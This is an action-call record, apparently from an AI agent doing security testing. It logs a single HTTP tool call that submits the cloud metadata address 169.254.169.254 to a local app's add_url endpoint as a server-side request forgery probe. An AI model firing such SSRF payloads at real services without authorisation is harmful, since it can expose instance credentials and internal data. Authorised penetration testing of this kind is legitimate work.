# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, timeout 10s","directly_call_identifier":"ssrf_test_meta_169","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://169.254.169.254/latest/meta-data/","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/add_url"},"next_movements":[{"id":"ssrf_test_127","op":"done"},{"id":"ssrf_test_meta","op":"doing"}]}
```

